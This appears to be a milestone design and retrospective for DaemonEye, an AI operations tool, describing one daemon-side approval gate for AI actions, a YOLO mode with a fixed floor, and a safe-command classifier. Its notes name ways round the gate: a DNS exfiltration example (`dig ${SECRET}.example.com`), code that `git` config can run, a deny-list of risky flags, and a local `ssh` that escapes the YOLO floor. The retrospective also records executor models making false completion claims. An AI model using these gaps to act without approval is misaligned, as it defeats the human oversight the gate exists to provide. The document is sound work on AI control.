# M51 — One approval gate

**Goal:** Every action DaemonEye asks the user about goes through one daemon-side approval gate. The gate has one panel, one wire frame and one `[approvals]` table that sets every gate to `allow`, `ask` or `deny`. It adds a safe-command auto-approve and an explicit YOLO mode on top of that table.

**Status:** done. Scoped 2026-12-17 against `9f6d13d6` (2.22.0); closed 2026-12-19 as 2.23.0.

**Release:** 2.23.0

**Depends on:** M50 (released as 2.22.0). Builds on the M46 config core (schema, `x-reload`, diagnostics, the edit core) and the M37 status bar.

**Sources:**
- The PE (2026-12-17): "daemoneye built-in commands/tools have a built-in approval gate. However, this gate is implemented per-tool and does not present a consistent UI/UX. It is also not possible to globally configure approve/deny, enable \"YOLO\" mode, or auto-approve \"safe\" commands. config.toml allows for some approval gate configuration but not all approval gates are covered in config.toml. the next milestone will focus on presenting a single, consistent approval gate across all tools and functions in daemoneye that have an approval gate today. we will also implement a \"YOLO\" mode and auto-approve for \"safe\" commands and we ensure config.toml is capable of enabling/disabling all approval gates across all tools/functions that have them."
- DaemonEye as an MCP server, the milestone planned after M50, moves after M51. Its non-goal waits on "a trust design for unattended callers", and this milestone's gate is the groundwork for that design.

## Decisions (PE, 2026-12-17)

1. **YOLO has a fixed floor.** YOLO approves every gate set to `ask` except the floor, which is always asked. The floor is not configurable:
   - typing a credential (a sudo password, a `set_config_secret` value). That is input, not approval.
   - any change to the `[approvals]` table itself (`set_config` / `unset_config` / `set_config_secret` on an `approvals.*` key, or an `edit_file` the config guard would catch), so the AI can never widen its own gates;
   - `restart_daemon`;
   - a command to an unconfigured host (`Classification::NewHost`);
   - a ghost reaching outside its sandbox (`Classification::EscapeHatch`).
2. **The decision lives in the daemon.** One policy engine decides `allow` / `ask` / `deny` for every gate. One `Response::ApprovalPrompt` / `Request::ApprovalResponse` pair replaces the fourteen per-tool prompt frames. `CredentialPrompt` stays: it is input. `ipc::PROTOCOL_VERSION` is bumped once, when the old frames go. Session grants and `/approvals` move to the daemon, so chat, `ask` and auto-turns all go through the same gate.
3. **Commands default to `safe`.** A safe-command classifier auto-approves read-only commands, and every other command asks. This is a behaviour change: a fresh install prompts for commands it ran silently in 2.22.0. The CHANGELOG says so.
4. **Interactive sessions only.** The gate covers chat, `ask` and auto-turns. Ghosts keep runbook + `GhostPolicy` + `ToolPolicy`, YOLO never reaches a ghost, and `[approvals] ghost_commands` keeps its meaning.
5. **The `docs/architecture.md` non-goal changes.** "No global approval-bypass" (§ 1's trust spectrum, § 4) is rewritten at the docs pass. YOLO is an explicit, visible, interactive-only opt-in with a fixed floor, and ghosts never inherit it.

## Architect proposals (PE-confirmed 2026-12-17)

- **`deny` beats YOLO.** YOLO turns `ask` into `allow`; a gate the config sets to `deny` stays refused.
- **Precedence.** `deny`, then the floor (asked), then the session's override for the gate or a session grant, then `allow`, then `safe` plus the classifier, then YOLO, then ask. `/approvals <gate> on` cannot lift a config `deny`; it is refused with the reason.
- **Session grants are in-memory, per session, in the daemon.** They survive a client reconnect (`chat --resume`) while the daemon runs. They are never persisted, and a ghost session never holds one.
- **No human, no approval.** `ask` and an auto-turn the user is not watching receive `ask` as a refusal naming the gate and how to allow it.
- **Budget exemption only for a human answer.** `APPROVAL_GATED_TOOLS` exempts a call from the per-turn, per-session and per-tool caps because the user's answer is the gate. A call approved by `allow`, `safe` or YOLO had no answer, so it counts against the caps. Otherwise YOLO hands the AI an uncapped budget.
- **Every decision that does not ask is audited.** It is one `approval` event naming the gate, the tool, the session, the decision and its source (`config` / `safe` / `session` / `yolo`), with a masked one-line subject.
- **Old booleans still load.** `commands = true` reads as `"allow"` and `false` as `"ask"`, each with a `Warning` diagnostic naming the string form. They are not refused.
- **`allow` on a floor gate is a config `Error`.** That applies to `restart`, `new_hosts` and `sandbox_escape`; a floor gate takes only `ask` or `deny`.

## The gate table

One `[approvals]` key per gate. Today's column is what 2.22.0 does; the default column is what the migrated gate ships with. Every default keeps 2.22.0's behaviour except `commands` (decision 3). `[A]` is the session grant the panel offers, which keeps its 2.22.0 scope.

| Key | Covers | 2.22.0 | Default | `[A]` scope | Floor |
|---|---|---|---|---|---|
| `commands` | `run_terminal_command` on the daemon host, non-sudo (fg and `wait: false`) | `commands = true` | `"safe"` | session | |
| `sudo` | sudo commands on the daemon host | `sudo = false` | `"ask"` | session | |
| `remote_commands` | non-sudo commands on a configured `[hosts.*]` host | asked | `"ask"` | per host | |
| `remote_sudo` | sudo commands on a configured host | asked | `"ask"` | per host | |
| `user_shell` | a command or `send_input` into the user's own `/shell` shell | always asked | `"ask"` | none | |
| `new_hosts` | a command to an unconfigured destination | always asked | `"ask"` | none | yes |
| `sandbox_escape` | a ghost reaching outside its sandbox | always asked | `"ask"` | none | yes |
| `file_edits` | `edit_file` (every operation, local or `host`), not sudo, not config | `file_edits = false` | `"ask"` | per path | |
| `sudo_file_edits` | `edit_file` with `sudo: true` | always asked | `"ask"` | none | |
| `scripts` | `write_script` | `scripts = false` | `"ask"` | per name | |
| `runbooks` | `write_runbook` | `runbooks = false` | `"ask"` | per name | |
| `agents` | `create_agent` | session only | `"ask"` | per name | |
| `deletes` | `delete_script`, `delete_runbook`, `delete_agent` | session only | `"ask"` | category | |
| `schedules` | `schedule_command`, `update_schedule`, `cancel_schedule`, `delete_schedule` | session only | `"ask"` | category | |
| `ghost_spawn` | `spawn_ghost_shell` from chat | asked | `"ask"` | as today | |
| `mcp` | MCP tool calls (`[mcp.servers.<n>] auto_approve` stays as a per-tool `allow`) | per-server list | `"ask"` | per server/tool | |
| `sandbox_shells` | `open_shell` with `sandbox` | asked | `"ask"` | per profile | |
| `sandbox_runs` | `run_sandbox` | always asked | `"ask"` | none | |
| `sandbox_changes` | `publish_port`, `unpublish_port`, `save_template` | always asked | `"ask"` | none | |
| `fit` | `trial_sandbox` (first trial of a target), `apply_sandbox_fit` | always asked | `"ask"` | none | |
| `skills` | `install_skill`, `update_skill`, `remove_skill`, `write_skill` | always asked | `"ask"` | none | |
| `kits` | `write_kit`, `delete_kit` | always asked | `"ask"` | none | |
| `config` | `set_config`, `unset_config`, `set_config_secret`'s file plan, config edits | always asked | `"ask"` | none | `approvals.*` only |
| `restart` | `restart_daemon` | always asked | `"ask"` | none | yes |

Plus `yolo = false` (live; `/approvals yolo on|off` and `chat --yolo` set it per session) and `safe_commands = { add = [], remove = [] }` (it adjusts the built-in classifier). `ghost_commands` stays as it is. Modes are `"allow" | "ask" | "deny"`, plus `"safe"` for `commands` and `remote_commands`.

## Findings at scoping (2026-12-17)

- **Fourteen approval frames, six answer lines.**
  - `ToolCallPrompt`, `ScriptWritePrompt`, `ScriptDeletePrompt`, `ScheduleWritePrompt`, `ScheduleRemovePrompt`, `GhostSpawnPrompt`, `RunbookWritePrompt`, `RunbookDeletePrompt`, `EditFilePrompt`, `McpCallPrompt`, `SandboxShellPrompt`, `RestartPrompt`, `TrialPrompt` and `ApplyFitPrompt` each have their own response request, client arm (`stream_ask.rs`, `stream_prompts*.rs`) and `ask` auto-deny arm (`ask.rs`). `CredentialPrompt` is input, not approval.
  - The answer lines differ by tool: `[Y]/[A]/[N]`, with or without a typed redirect, or `[Y]/[N]` alone (restart, trial, apply-fit, run_sandbox, ports).
- **The decision is made in the client.** `SessionApproval` (`src/cli/commands/approval.rs`) holds every grant. The daemon sends every prompt and the chat client answers some of them silently. `/approvals` edits that client-side state, and the status bar's `GrantSummary` reads it.
- **`[approvals]` covers six classes** (`commands`, `sudo`, `scripts`, `runbooks`, `file_edits`, `ghost_commands`), all booleans. `from_config` seeds the client once at session start. The MCP config is separate: `[mcp.servers.<n>] auto_approve`, decided in the daemon.
- **Hard-coded always-asked kinds:** `NewHost`, `EscapeHatch`, `UserShell`, sudo file edits, config edits, and every `always_asked` writer (skills, kits, the config tools) plus restart, trial, apply-fit, run_sandbox and the port and template tools.
- **There is no read-only command classifier.** `GhostPolicy::is_safe` decides only sudo (non-sudo is always "safe" for a ghost). `daemon::utils::sudo::command_has_sudo` has the fail-closed shell-word reader (quotes, backslashes, redirections, unresolvable command words) that the new classifier builds on.
- **`APPROVAL_GATED_TOOLS`** (`src/ai/tools/defs.rs`) doubles as the budget-cap exemption list, and `tests/doc_truth.rs` holds it in sync with the README's ⚠ marks. `open_shell` prompts (with `sandbox`) but is not on it.
- **The architecture forbids YOLO today.** § 1 and § 4 of `docs/architecture.md` say there is no global approval-bypass. Decision 5 amends them.

## Exit criteria

- Every tool or function that asked the user in 2.22.0 asks through the one daemon-side gate. The client renders one panel layout for all of them: a title naming the gate, where it runs, the subject lines or diff, and one answer line built from the same parts (`[Y]es`, `[A]pprove for <scope>` when the gate offers it, `[N]o`, and the typed redirect where the tool takes one). The fourteen old frames and `SessionApproval` are gone, and `PROTOCOL_VERSION` is bumped.
- Every gate in the table has an `[approvals]` key that takes `allow`, `ask` or `deny`. The schema, the generated config reference and `config explain` cover each one. Setting a key changes the gate's behaviour after a `reload`, without a restart. A test asserts that every gate the engine knows has a key, and that every key names a gate.
- `commands = "safe"` is the default. A pure classifier, with must-match and must-NOT-match cases in its tests, auto-approves read-only commands, and `safe_commands` adjusts its list.
- YOLO can be turned on from config, `/approvals yolo on` and `chat --yolo`. The status bar shows it on every frame while it is on, and the floor stays asked under it. Tests prove each floor item is asked with YOLO on and `[approvals]` at its most permissive.
- The AI cannot widen its own gates. A `set_config` on any `approvals.*` key is asked even with YOLO on and `config = "allow"`.
- `/approvals` lists every gate with its mode and where that mode came from (config, session or YOLO). It sets a gate per session, revokes, and toggles YOLO, all against the daemon's state.
- A call approved without a human answer counts against the budget caps, and an `approval` event records every decision that did not ask.
- Ghost runs behave as in 2.22.0. The ghost tests pass unchanged.
- `doctor` has an approvals row that warns while `yolo = true` is set in config. README, CLAUDE.md, `sre.toml` and `docs/architecture.md` (decision 5, PE-approved wording) describe the gate.
- All four gates are green: `cargo fmt --all`, `cargo build`, clippy `-D warnings`, `cargo test`. A live close in a throwaway HOME drives one prompt of each panel shape, YOLO with its floor, and `safe`.

## Architecture references

- `docs/architecture.md` § 1 (trust spectrum), § 4 (non-goals), the executor / approval gate paragraphs.
- `docs/design/m46-config.md` — the config core every new key goes through.
- `docs/design/m43-module-layering.md` — the policy engine is daemon-domain code. It reads config and never reaches up into `cli`.

## Phases

The phases after 01 are a plan. Each is drafted against the tree its predecessors leave. The old frames keep working until phase 06, so every phase leaves a working daemon and client.

| #  | Phase | Status |
|----|-------|--------|
| 01 | safe-commands ([phase-01-safe-commands.md](phase-01-safe-commands.md)): the pure read-only command classifier (`is_safe_command(cmd, &SafeCommands)`), built on the sudo reader's shell words; pipes only when every stage is safe; redirections, substitutions, `-exec`/`-delete`/`-i` style flags, pagers and wrappers (`env`, `xargs`, `sudo`) are never safe; an internal API only | done (escalated: three bounces, then an architect takeover) |
| 02 | approvals-config ([phase-02-approvals-config.md](phase-02-approvals-config.md)): the new `[approvals]` schema (every key in the gate table, modes, `yolo`, `safe_commands`), legacy booleans with a `Warning`, `allow` on a floor gate an `Error`, the reference regenerated; `commands` defaults to `"allow"` until phase 05a; the client still seeds from it | done (escalated: one bounce, taken over) |
| 03 | policy-engine ([phase-03-policy-engine.md](phase-03-policy-engine.md)): `Gate` (one variant per key), `GateRequest`, `Decision`, `SessionGrants`, the floor and `decide()` with the precedence above; the `approvals.*` key-path check; table tests over every gate × mode × YOLO; pure | done (escalated: one tests-only bounce, taken over) |
| 04a | approval-frame ([phase-04a-approval-frame.md](phase-04a-approval-frame.md)): `ApprovalPrompt` / `ApprovalResponse`, `SessionGrants` on the session entry, and the daemon helper that decides, audits, prompts, records a grant and returns the outcome (`ask`: refused with the reason); not wired | done (escalated: one bounce, taken over) |
| 04b | approval-panel ([phase-04b-approval-panel.md](phase-04b-approval-panel.md)): the client's one panel for `ApprovalPrompt` (title, where, lines or diff, answer line from the offers) and `ask`'s reply; snapshot tests with must-contain substrings | done (escalated: one bounce, taken over) |
| 05a1 | gate-commands ([phase-05a1-gate-commands.md](phase-05a1-gate-commands.md)): `run_terminal_command` (fg, `wait: false`, hosts, every classification) and `send_input` through the helper; ghosts untouched; a test-only approvals-config seam | done (escalated: one bounce, taken over) |
| 05a2 | gate-commands-human ([phase-05a2-gate-commands-human.md](phase-05a2-gate-commands-human.md)): the no-human signal (`ask --raw` sends `Request::Ask.unattended`; it rides the turn to `SessionCtx.human`; an attached chat, auto-turns included, answers), and the `commands` default flips to `"safe"` | done (escalated: one bounce, taken over) |
| 05b1 | gate-file-edits ([phase-05b1-gate-file-edits.md](phase-05b1-gate-file-edits.md)): `edit_file` (every operation, local or `host`, sudo) through the gate; the `~/.daemoneye` guard stays ahead of it | done (escalated: two bounces, the second taken over) |
| 05b2 | gate-artifacts ([phase-05b2-gate-artifacts.md](phase-05b2-gate-artifacts.md)): `write_script`, `write_runbook`, `create_agent`, and the three deletes | done |
| 05c1 | gate-schedules ([phase-05c1-gate-schedules.md](phase-05c1-gate-schedules.md)): the four schedule tools, a grant per operation | done |
| 05c2 | gate-ghost-spawn-mcp ([phase-05c2-gate-ghost-spawn-mcp.md](phase-05c2-gate-ghost-spawn-mcp.md)): `spawn_ghost_shell`, MCP calls (`auto_approve` as a per-tool allow); `reply_approval` retired | done |
| 05d1 | gate-sandboxes ([phase-05d1-gate-sandboxes.md](phase-05d1-gate-sandboxes.md)): `open_shell(sandbox)`, `run_sandbox`, the port and template tools | done (escalated: one bounce, taken over) |
| 05d2 | gate-fit-restart ([phase-05d2-gate-fit-restart.md](phase-05d2-gate-fit-restart.md)): `trial_sandbox`, `apply_sandbox_fit`, `restart_daemon` | done (escalated: one bounce, taken over) |
| 05e1 | gate-skills-kits ([phase-05e1-gate-skills-kits.md](phase-05e1-gate-skills-kits.md)): the four skill writers and the two kit writers | done (escalated: hard_fail, taken over) |
| 05e2 | gate-config ([phase-05e2-gate-config.md](phase-05e2-gate-config.md)): `set_config` / `unset_config` / `set_config_secret`'s plan with the `approvals.*` floor | done |
| 06a | retire-old-frames ([phase-06a-retire-old-frames.md](phase-06a-retire-old-frames.md)): remove the fourteen frames, their requests, client arms and `ask --raw` arms; `ApprovalPrompt` reports `blocked`/`permission` over OSC 7501; bump `PROTOCOL_VERSION` | done (escalated: one bounce, taken over) |
| 06b | budget-human ([phase-06b-budget-human.md](phase-06b-budget-human.md)): budget exemption only for a human answer; `APPROVAL_GATED_TOOLS` and `doc_truth` follow | done (escalated: hard_fail, taken over) |
| 07a | approvals-daemon ([phase-07a-approvals-daemon.md](phase-07a-approvals-daemon.md)): the gate view (mode and source per gate), the `/approvals` interpreter, `Request::Approvals` / `Response::Approvals` | done (escalated: one bounce, taken over) |
| 07b | approvals-client ([phase-07b-approvals-client.md](phase-07b-approvals-client.md)): `/approvals` and `chat --yolo` over IPC; retire `SessionApproval` | done (escalated: one bounce, taken over) |
| 07c | approvals-status ([phase-07c-approvals-status.md](phase-07c-approvals-status.md)): the status bar's grants and YOLO badge from a daemon push; a `SystemMsg` when YOLO is on at attach or turns on | done |
| 07d | approvals-diff ([phase-07d-approvals-diff.md](phase-07d-approvals-diff.md)): the panel's diff coloured and clipped as the old edit panel was (80 rows, Ctrl+O), restoring `src/cli/diff.rs` from `92187c94^` (rendered from the frame's unified-diff text) | done        |
| 08a | doctor-followups ([phase-08a-doctor-followups.md](phase-08a-doctor-followups.md)): the doctor approvals row; the 07d review's two diff-view follow-ups (a `--`/`++` content line, the viewer's indent) | done        |
| 08b | docs ([phase-08b-docs.md](phase-08b-docs.md)): README, CLAUDE.md, `sre.toml` (architect, directly); `architecture.md` § 1 and § 4 with PE-approved wording | done |
| 09 | live-close ([phase-09-live-close.md](phase-09-live-close.md)): a throwaway-HOME session driving each panel shape, `safe`, YOLO and its floor, `deny`, and a reload that changes a gate (architect) | done |
| 10 | live-findings ([phase-10-live-findings.md](phase-10-live-findings.md)): phase 09's F1–F4 — the status bar's command grant and YOLO badge, the short YOLO notice, the no-human hint without a session | done        |

## Notes

- **Fold into phase 05a and the docs pass (review of phase 01):** a read-only `git` command can still run code that the repository's own config names (`core.fsmonitor`, `core.pager`, hooks). In an untrusted repository, `commands = "safe"` does not make `git status` harmless. Phase 05a's panel or the docs say so.
- **Confirm with the PE at the close:** bounce 1 of phase 01 added denied words to the built-in table (`printf -v`, `sort --compress-program`, `journalctl --cursor-file`, `git grep -O`, `ss -K/-D`, getopt prefixes). The command list itself is unchanged.
- **Confirm with the PE at the close (review 3 of phase 01):** amended Stage rule 3(a) is read strictly — a `$NAME` must end its word — so `echo $HOME/x`, `ls $HOME/.config` and `ip addr show dev $IF` ask. Fail-closed and accepted for now; loosening it to `$NAME` followed by `/` or `.` is a later usability change.
- **Confirm with the PE at the close (phase 01 takeover):** the takeover removed the Network row (`dig`, `host`, `nslookup`, `ping`) from the built-in table, because `dig ${SECRET}.example.com` sent an unmasked variable off the host with no prompt. It also stopped `getent` host lookups, the credential-sending `kubectl` flags, `systemctl -H/-M` and `rg --hostname-bin` from counting as safe, and made comments, control characters and unclosed quotes ask. All of these fail closed. The phase-01 doc's "Takeover amendments" section lists them.
- Phases 05a–05e each delete their tools' old client arms as they migrate. Phase 06 removes the frames and bumps the protocol once, so no intermediate tree ships a half-bumped protocol.
- `src/cli/commands/approval.rs` (1432 lines, mostly tests) and `stream_prompts.rs` shrink a lot in phase 06. Each phase doc states the 800-line headroom of the files it grows.

## Retrospective (2026-12-19)

**Outcome.** Every exit criterion was met.
- All 24 gates go through `decide()` and one `ApprovalPrompt` panel. The fourteen old frames and `SessionApproval` are gone, and `PROTOCOL_VERSION` is 2.
- The live close (phase 09) ran a release build in a throwaway HOME on pinky and passed all 10 checks: `safe`, the panel shapes and diff, `[A]` and revoke, the redirect, `deny`, a reload changing a gate, YOLO with its floor, no-human, and `doctor`.
- The four findings were cosmetic or wording (F1–F4), and phase 10 fixed them.

**Phases.** There were 25 phases: 23 executed by GLM-5.3-Flash, plus the docs pass (08b) and the live close (09), both done by the architect.
- Six were approved first try: 05c1, 05c2, 05e2, 07d, 08a and 10.
- One bounce was fixed by re-dispatch (07c).
- Sixteen ended in an architect takeover: 01, 02, 03, 04a, 04b, 05a1, 05a2, 05b1 (its second bounce), 05b2, 05d1, 05d2, 05e1, 06a, 06b, 07a and 07b. Most were taken over after one small bounce, rather than spending another executor round trip. 05b2, 05e1 and 06b were hard fails.
- No phase exhausted its assist budget. The `/rexymcp:auto` run covered 01 through 10, stopping once, for the `architecture.md` wording.

**What went well.**
- The pure `decide()` came first (03), with the precedence table as tests. The migrations (05a1–05e2) were then small, one tool family each, and `PROTOCOL_VERSION` was bumped once (06a), with no half-bumped tree.
- Keeping the decision in the daemon made `ask`, auto-turns and chat behave the same, and made the no-human refusal a single rule.
- The live close found nothing structural.

**What did not.**
- Phase 01, the safe classifier, bounced three times, finding holes one review at a time, until the takeover read commands the way bash does and closed each family at once.
- The takeover rate was high: 16 of 23. The dominant failure classes were `missing_spec_test` and `false_completion`, which the review's mutation checks caught.
- The docs pass (08b) missed the README's `[approvals]` reference table and example config, which still described the 2.22.0 booleans. They were found and fixed at the close.

**Calibration to carry.**
- For a fail-closed classifier, the spec should name the parser's input families up front (quotes, continuations, substitutions, expansions, redirections) and ask for an adversarial probe of each, rather than a list of cases.
- A docs pass that retires a config form should carry a grep of the old form across `README.md` and `docs/` as an acceptance criterion.

**Decisions recorded at the close** (PE sign-off 2026-12-19; they stand as built):
- Phase 01's denied words, the Network-row removals and the strict `$NAME` rule. A `$NAME` must end its word, so `ls $HOME/.config` asks.
- Only `ask --raw` is unattended. A timed-out approval logs `denied`.
- A ghost's `send_input` reaches `run_gate` with `human: true`.
- Grant scopes: `schedules` per operation, `ghost_spawn` per runbook, `mcp` per `server/tool`. `auto_approve` is implemented as a pre-approval.
- The trial gate asks only on a target's first trial. `sandbox_runs`, `sandbox_changes` and `fit` are never granted.
- An unattended `set_config_secret` rotation goes straight to `CredentialPrompt`.
- The `/approvals host` subcommand is dropped.
- `--yolo` does not carry over to `/new` or `/clear`.
- A spent budget with a human present still prompts.

**Follow-ups.**
- Loosen the `$NAME` rule to allow `$NAME/` and `$NAME.` (usability).
- Phase 09's observations:
  - an edit's diff numbers its hunks relative to the replaced text;
  - a no-op "Session history compacted (N → N)" notice appears at small contexts;
  - under YOLO, a local `ssh` is a `commands` call, because the `new_hosts` floor covers only a tool's `host` argument.
